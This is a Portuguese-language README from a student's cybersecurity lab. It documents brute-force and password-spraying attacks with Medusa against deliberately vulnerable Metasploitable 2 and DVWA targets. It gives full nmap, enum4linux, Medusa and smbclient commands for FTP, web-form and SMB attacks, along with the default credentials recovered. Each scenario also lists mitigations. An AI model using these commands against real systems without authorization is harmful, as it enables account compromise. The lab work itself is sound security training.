# 🔐 Cyber Lab Medusa - Simulação de Ataques de Força Bruta

## 📌 Descrição do Projeto

Este projeto foi desenvolvido como parte de um laboratório prático de **cibersegurança**, com o objetivo de simular ataques de força bruta utilizando o Kali Linux e a ferramenta Medusa em ambientes vulneráveis.

Os cenários explorados incluem:

* Ataque em serviço **FTP**
* Ataque em formulário web (**DVWA**)
* Enumeração e **Password Spraying em SMB**

O foco principal é demonstrar vulnerabilidades reais e aplicar medidas de mitigação baseadas em boas práticas de segurança.

---

## 🎯 Objetivo

Simular ataques de autenticação para:

* Identificar falhas de segurança
* Explorar credenciais fracas
* Validar acessos indevidos
* Propor soluções de mitigação

---

## 🖥️ Ambiente de Laboratório

| Máquina          | Função                   |
| ---------------- | ------------------------ |
| Kali Linux       | Máquina atacante         |
| Metasploitable 2 | Máquina vulnerável       |
| DVWA             | Aplicação web vulnerável |
| VirtualBox       | Virtualização            |
| Rede             | Host-only                |

---

## 📂 Estrutura do Projeto

```
CYBER-LAB-MEDUSA/
├── 01-wordlists/
├── 02-comandos/
├── 03-relatorio/
├── 04-imagens/
└── README.md
```

---

## 🧠 Estratégia das Wordlists

As wordlists foram criadas manualmente com base em credenciais comuns, simulando cenários reais de ataques de força bruta e password spraying.

---

# ⚔️ Cenário 1: Ataque de Força Bruta em FTP

## 🔍 Enumeração

```bash
nmap -e eth0 -sT -Pn -vv 192.168.56.101
```

✔ Porta 21 (FTP) identificada como aberta

---

## 🚀 Ataque com Medusa

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

---

## ✅ Resultado

* Usuário: `msfadmin`
* Senha: `msfadmin`

✔ Acesso ao FTP obtido com sucesso

---

## ⚠️ Vulnerabilidades

* Senhas fracas
* Falta de bloqueio por tentativas
* Usuários padrão ativos

---

## 🛡️ Mitigações

* Política de senhas fortes
* Account lockout
* Desativar login anônimo
* Uso de SFTP/FTPS
* Monitoramento de logs

---

# 🌐 Cenário 2: Ataque em Formulário Web (DVWA)

## 🔍 Análise da Requisição

Parâmetros identificados:

```
username=admin  
password=123456  
Login=Login  
```

Mensagem de erro:

```
Login failed
```

---

## 🚀 Ataque com Medusa

```bash
medusa -h 192.168.56.101 \
-U users.txt \
-P pass.txt \
-M web-form \
-m "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
-t 6
```

---

## ✅ Resultado

* Usuário: `admin`
* Senha: `password`

✔ Acesso ao DVWA obtido com sucesso

---

## ⚠️ Vulnerabilidades

* Ausência de proteção contra brute force
* Sem rate limiting
* Mensagem de erro previsível

---

## 🛡️ Mitigações

* CAPTCHA
* Rate limiting
* Bloqueio por IP
* MFA
* Implementação de WAF

---

# 🖥️ Cenário 3: SMB - Enumeração + Password Spraying

## 🔍 Enumeração

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

---

## 🚀 Ataque com Medusa

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

---

## ✅ Resultado

* Usuário: `msfadmin`
* Senha: `msfadmin`

✔ Acesso ao SMB validado com sucesso

---

## 🔐 Validação

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## ⚠️ Vulnerabilidades

* Enumeração sem autenticação
* Senhas fracas
* Sem bloqueio por tentativas

---

## 🛡️ Mitigações

* Política de senhas fortes
* Bloqueio por tentativas
* Desativar enumeração anônima
* Restrição por IP
* Monitoramento de logs

---

# 📊 Conclusão

O ambiente apresentou múltiplas vulnerabilidades relacionadas a autenticação fraca e ausência de mecanismos de proteção contra ataques automatizados.

Os testes demonstraram como ferramentas como o Medusa podem explorar rapidamente essas falhas, comprometendo serviços críticos.

---

# 🚨 Recomendações Gerais

* Implementação de senhas fortes
* Uso de autenticação multifator (MFA)
* Monitoramento contínuo de logs
* Hardening de serviços
* Uso de protocolos seguros

---

# 📸 Evidências

As evidências dos testes estão organizadas na pasta:

```
/04-imagens/
```

Separadas por cenário:

* FTP
* DVWA
* SMB

---

# 📚 Aprendizados

* Execução prática de ataques de força bruta
* Uso da ferramenta Medusa em diferentes protocolos
* Análise de vulnerabilidades reais
* Importância de controles de autenticação

---

# ⚠️ Aviso Legal

Este projeto foi desenvolvido exclusivamente para fins educacionais, em ambiente controlado e autorizado.
O uso dessas técnicas em ambientes reais sem permissão é ilegal.

---

# 👨‍💻 Autor

Wellington Fernandes

LinkedIn: https://linkedin.com/in/wellington-fernandes93  



🔐 Estudante de Cibersegurança  
📚 Projeto desenvolvido no curso **Riachuelo - Cibersegurança**  
🏫 Plataforma: **DIO (Digital Innovation One)**  

💼 Focado em Segurança da Informação e Pentest
